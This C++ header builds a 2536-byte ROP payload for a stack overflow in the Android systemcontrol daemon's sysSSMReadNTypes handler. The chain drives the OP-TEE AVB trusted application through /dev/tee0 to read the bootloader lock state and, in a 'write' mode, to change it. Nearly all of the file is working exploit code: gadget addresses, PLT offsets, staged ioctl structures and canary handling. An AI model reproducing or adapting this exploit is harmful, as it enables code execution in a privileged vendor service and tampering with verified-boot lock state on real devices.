// Stage 5 ROP payload builder for /vendor/bin/systemcontrol (stock 15640252).
//
// Faithful C++ port of the builder in reference/stage5_rop_design.py:
// after the ISystemControl
// sysSSMReadNTypes stack overflow, the 2536-byte (634-word) payload drives
// /dev/tee0 (OP-TEE AVB TA):
//   open("/dev/tee0", O_RDWR)
//   TEE_IOC_VERSION
//   TEE_IOC_OPEN_SESSION (UUID 023f8f1a-292a-432b-8fc4-de8471358067,
//                         TEE_IOCTL_LOGIN_PUBLIC)
//   TEE_IOC_INVOKE(func=2 TA_AVB_CMD_READ_LOCK_STATE, VALUE_OUTPUT, a=~0)
//     (mode read; the stage-6 "write" mode uses func=3
//      TA_AVB_CMD_WRITE_LOCK_STATE, VALUE_INPUT, a=0 instead)
//   open("/mnt/vendor/param/pq/tee_result", O_WRONLY|O_CREAT|O_TRUNC, 0644)
//   write(fd, &params[0].a, 4)
//   (then the chain crashes at 0x41414141 and init restarts systemcontrol)
//
// The WRITE_LOCK_STATE (func=3) variant must only be used on a locked/green
// unit with explicit approval.
//
// Pure C++ (no Android headers) so the same header is compiled into the JNI
// library and into the host parity test tools/stage5_builder_test.cpp.

#ifndef SSM_STAGE5_PAYLOAD_H
#define SSM_STAGE5_PAYLOAD_H

#include <cstdint>
#include <cstring>

namespace ssm_stage5 {

constexpr int kPayloadSize = 2536;   // 0x9e8
constexpr int kPayloadWords = 634;   // 2536 / 4

// ---- systemcontrol vaddrs (Thumb entry points carry bit0=1 in the payload) --
constexpr uint32_t kPop8V = 0x32EA4u;      // pop {r0..r6, pc}
constexpr uint32_t kCallV = 0x454E2u;      // blx r3 ; mov r4,r0 ; ... canary chk ; pop {r4,pc}
constexpr uint32_t kCallSpV = 0x454E0u;    // add r1,sp,#0xc ; blx r3 ; (same continuation)
constexpr uint32_t kPop123V = 0x58544u;    // pop {r1,r2,r3,pc}
constexpr uint32_t kStoreR0V = 0x3137Cu;   // str r0,[r4] ; pop {r4,pc}
constexpr uint32_t kLoadR0V = 0x3136Au;    // ldr r0,[r4] ; cmp r0,#0 ; popne {r4,pc}

constexpr uint32_t kPltIoctl = 0x5C8C0u;
constexpr uint32_t kPltOpen = 0x5CB30u;
constexpr uint32_t kPltWrite = 0x5DB90u;
constexpr uint32_t kPltMemcpy = 0x5E000u;

// ---- .bss scratch layout (base + 0x7f700 .. base + 0x7f8d8) ----------------
constexpr uint32_t kBssOff = 0x7F700u;
constexpr uint32_t kFdSlotOff = kBssOff + 0x00u;
constexpr uint32_t kVersionOff = kBssOff + 0x10u;
constexpr uint32_t kBuf1Off = kBssOff + 0x20u;
constexpr uint32_t kBuf2Off = kBssOff + 0x30u;
constexpr uint32_t kPathTeeOff = kBssOff + 0x40u;
constexpr uint32_t kPathResultOff = kBssOff + 0x50u;
constexpr uint32_t kOpenSessOff = kBssOff + 0x80u;
constexpr uint32_t kInvokeOff = kBssOff + 0x140u;

// ---- TEE ABI constants -----------------------------------------------------
constexpr uint32_t kTeeIocVersion = 0x800CA400u;
constexpr uint32_t kTeeIocOpenSession = 0x8010A402u;
constexpr uint32_t kTeeIocInvoke = 0x8010A403u;
constexpr uint32_t kORdwr = 2u;
constexpr uint32_t kOWronlyCreatTrunc = 0x241u;
constexpr uint32_t kMode0644 = 0x1A4u;

// AVB TA UUID as RFC-4122 octets (same bytes as unlock_once.c / read_state.c).
constexpr uint8_t kUuidAvb[16] = {
    0x02, 0x3F, 0x8F, 0x1A, 0x29, 0x2A, 0x43, 0x2B,
    0x8F, 0xC4, 0xDE, 0x84, 0x71, 0x35, 0x80, 0x67,
};

// ---- TEE_IOC_INVOKE per-mode arguments ------------------------------------
enum Stage5Mode : uint32_t {
    kModeReadLockState = 2,   // TA_AVB_CMD_READ_LOCK_STATE
    kModeWriteLockState = 3,  // TA_AVB_CMD_WRITE_LOCK_STATE
};

inline uint32_t stage5_invoke_func(Stage5Mode mode) { return static_cast<uint32_t>(mode); }
inline uint32_t stage5_invoke_attr(Stage5Mode mode) {
    return mode == kModeWriteLockState ? 1u : 2u;  // VALUE_INPUT : VALUE_OUTPUT
}
inline uint64_t stage5_invoke_a(Stage5Mode mode) {
    return mode == kModeWriteLockState ? 0ull : 0xFFFFFFFFull;
}

inline void put32(uint8_t* p, int off, uint32_t v) {
    p[off + 0] = static_cast<uint8_t>(v & 0xffu);
    p[off + 1] = static_cast<uint8_t>((v >> 8) & 0xffu);
    p[off + 2] = static_cast<uint8_t>((v >> 16) & 0xffu);
    p[off + 3] = static_cast<uint8_t>((v >> 24) & 0xffu);
}

inline void put64(uint8_t* p, int off, uint64_t v) {
    for (int i = 0; i < 8; ++i) {
        p[off + i] = static_cast<uint8_t>((v >> (8 * i)) & 0xffu);
    }
}

// Build the 2536-byte payload for READ_LOCK_STATE (func=2) or
// WRITE_LOCK_STATE (func=3). Returns true iff exactly kPayloadSize bytes were
// emitted. `base` is the leaked daemon load bias and `canary` the leaked stack
// canary; both are runtime values.
inline bool stage5_build_payload_mode(uint32_t base, uint32_t canary, Stage5Mode mode,
                                      uint8_t* out) {
    if (out == nullptr) return false;
    std::memset(out, 0, kPayloadSize);

    const uint32_t pop8 = base + (kPop8V | 1u);
    const uint32_t call = base + (kCallV | 1u);
    const uint32_t callsp = base + (kCallSpV | 1u);
    const uint32_t pop123 = base + (kPop123V | 1u);
    const uint32_t store = base + (kStoreR0V | 1u);
    const uint32_t load = base + (kLoadR0V | 1u);
    const uint32_t plt_ioctl = base + kPltIoctl;
    const uint32_t plt_open = base + kPltOpen;
    const uint32_t plt_write = base + kPltWrite;
    const uint32_t plt_memcpy = base + kPltMemcpy;
    const uint32_t fd_slot = base + kFdSlotOff;
    const uint32_t version = base + kVersionOff;
    const uint32_t buf1 = base + kBuf1Off;
    const uint32_t buf2 = base + kBuf2Off;
    const uint32_t path_tee = base + kPathTeeOff;
    const uint32_t path_result = base + kPathResultOff;
    const uint32_t opensess = base + kOpenSessOff;
    const uint32_t invoke = base + kInvokeOff;

    // ---- staging blobs (same bytes as stage5_rop_design.tee_blobs) --------
    static const uint8_t kTeePath[] = "\0/dev/tee0";                 // 11 B
    static const uint8_t kResultPath[] = "\0/mnt/vendor/param/pq/tee_result";  // 33 B
    uint8_t version_blob[12] = {0};
    uint8_t buf1_blob[16] = {0};
    put32(buf1_blob, 0, opensess);
    put32(buf1_blob, 8, 184);
    uint8_t buf2_blob[16] = {0};
    put32(buf2_blob, 0, invoke);
    put32(buf2_blob, 8, 152);
    uint8_t opensess_blob[184] = {0};
    std::memcpy(opensess_blob, kUuidAvb, 16);
    put32(opensess_blob, 32, 0);            // clnt_login = TEE_IOCTL_LOGIN_PUBLIC
    put32(opensess_blob, 40, 0);            // session (output)
    put32(opensess_blob, 44, 0xFFFFFFFFu);  // ret
    put32(opensess_blob, 52, 4);            // num_params = 4
    uint8_t invoke_blob[152] = {0};
    put32(invoke_blob, 0, stage5_invoke_func(mode));
    put32(invoke_blob, 4, 0);               // session (filled at runtime)
    put32(invoke_blob, 8, 0);               // cancel_id
    put32(invoke_blob, 12, 0xFFFFFFFFu);    // ret
    put32(invoke_blob, 16, 0);              // ret_origin
    put32(invoke_blob, 20, 4);              // num_params = 4
    put64(invoke_blob, 24, stage5_invoke_attr(mode));  // params[0].attr
    put64(invoke_blob, 32, stage5_invoke_a(mode));     // params[0].a
    put64(invoke_blob, 40, 0);              // params[0].b
    // params[0].c at 48 remains 0
    uint8_t shifted[153];
    shifted[0] = 0;
    std::memcpy(shifted + 1, invoke_blob, 152);

    struct Stage {
        uint32_t dst_off;
        const uint8_t* data;
        int len;
    };
    const Stage stages[] = {
        {kPathTeeOff, kTeePath, static_cast<int>(sizeof(kTeePath))},
        {kPathResultOff, kResultPath, static_cast<int>(sizeof(kResultPath))},
        {kVersionOff, version_blob, 12},
        {kBuf1Off, buf1_blob, 16},
        {kBuf2Off, buf2_blob, 16},
        {kOpenSessOff, opensess_blob, 104},
        {kOpenSessOff + 104, opensess_blob + 104, 80},
        // invoke blob is staged shifted by one leading 0x00 so that the first
        // source byte passed to CALLSP is even regardless of func (2 or 3).
        {kInvokeOff - 1, shifted, 104},
        {kInvokeOff - 1 + 104, shifted + 104, 49},
    };

    int off = 0;
    auto ensure = [&](int n) -> bool { return off >= 0 && off + n <= kPayloadSize; };
    auto emit_pop8 = [&](uint32_t r0, uint32_t r1, uint32_t r2, uint32_t r3,
                         uint32_t pc, uint32_t r4 = 0, uint32_t r5 = 0,
                         uint32_t r6 = 0) -> bool {
        if (!ensure(32)) return false;
        const uint32_t vals[8] = {r0, r1, r2, r3, r4, r5, r6, pc};
        for (int i = 0; i < 8; ++i) put32(out, off + 4 * i, vals[i]);
        off += 32;
        return true;
    };
    auto emit_pop123 = [&](uint32_t r1, uint32_t r2, uint32_t r3, uint32_t pc) -> bool {
        if (!ensure(16)) return false;
        const uint32_t vals[4] = {r1, r2, r3, pc};
        for (int i = 0; i < 4; ++i) put32(out, off + 4 * i, vals[i]);
        off += 16;
        return true;
    };
    auto emit_tail_jump = [&](uint32_t next_pc) -> bool {
        if (!ensure(8)) return false;
        put32(out, off, 0);
        put32(out, off + 4, next_pc);
        off += 8;
        return true;
    };
    auto emit_call_block = [&](uint32_t out_r4, uint32_t out_pc,
                               const uint8_t* data, int data_len) -> bool {
        if (!ensure(128)) return false;
        const int frame = off;
        if (data != nullptr) {
            if (data_len > 104 || data_len < 0) return false;
            if (data_len > 0 && (data[0] & 1u) != 0) return false;
            std::memcpy(out + frame + 12, data, static_cast<size_t>(data_len));
        }
        put32(out, frame + 116, canary);
        put32(out, frame + 120, out_r4);
        put32(out, frame + 124, out_pc);
        off += 128;
        return true;
    };

    // ---- overflow header: payload[0..0xf]; ROP SP = payload+0x10 ---------
    put32(out, 0, 0);              // local / r0
    put32(out, 4, canary);
    put32(out, 8, 0);              // saved r7
    put32(out, 12, pop8);          // PC -> pop {r0..r6,pc}
    off = 16;

    // ---- phase 0: stage strings/structs into .bss via memcpy -------------
    for (const Stage& s : stages) {
        if (!emit_pop8(base + s.dst_off, 0, static_cast<uint32_t>(s.len), plt_memcpy,
                       callsp)) {
            return false;
        }
        if (!emit_call_block(0, pop8, s.data, s.len)) return false;
    }

    // ---- phase 1: open("/dev/tee0", O_RDWR) -> fd -> store ---------------
    if (!emit_pop8(path_tee + 1, kORdwr, 0, plt_open, call)) return false;
    if (!emit_call_block(fd_slot, store, nullptr, 0)) return false;
    if (!emit_tail_jump(pop123)) return false;

    // ---- TEE_IOC_VERSION (fd still in r0) --------------------------------
    if (!emit_pop123(kTeeIocVersion, version, plt_ioctl, call)) return false;
    if (!emit_call_block(fd_slot, load, nullptr, 0)) return false;
    if (!emit_tail_jump(pop123)) return false;

    // ---- TEE_IOC_OPEN_SESSION -------------------------------------------
    if (!emit_pop123(kTeeIocOpenSession, buf1, plt_ioctl, call)) return false;
    if (!emit_call_block(0, pop8, nullptr, 0)) return false;

    // ---- copy session (opensess+40) into invoke+4 ------------------------
    if (!emit_pop8(invoke + 4, opensess + 40, 4, plt_memcpy, call)) return false;
    if (!emit_call_block(fd_slot, load, nullptr, 0)) return false;
    if (!emit_tail_jump(pop123)) return false;

    // ---- TEE_IOC_INVOKE func=2 READ_LOCK_STATE ---------------------------
    if (!emit_pop123(kTeeIocInvoke, buf2, plt_ioctl, call)) return false;
    if (!emit_call_block(0, pop8, nullptr, 0)) return false;

    // ---- open("/mnt/vendor/param/pq/tee_result", O_WRONLY|O_CREAT|O_TRUNC) --
    if (!emit_pop8(path_result + 1, kOWronlyCreatTrunc, kMode0644, plt_open, call)) {
        return false;
    }
    if (!emit_call_block(0, pop123, nullptr, 0)) return false;

    // ---- write(fd2, invoke+32 (params[0].a), 4) --------------------------
    if (!emit_pop123(invoke + 32, 4, plt_write, call)) return false;
    if (!emit_call_block(0, 0x41414141u, nullptr, 0)) return false;

    return off == kPayloadSize;
}

inline bool stage5_build_payload(uint32_t base, uint32_t canary, uint8_t* out) {
    return stage5_build_payload_mode(base, canary, kModeReadLockState, out);
}

}  // namespace ssm_stage5

#endif  // SSM_STAGE5_PAYLOAD_H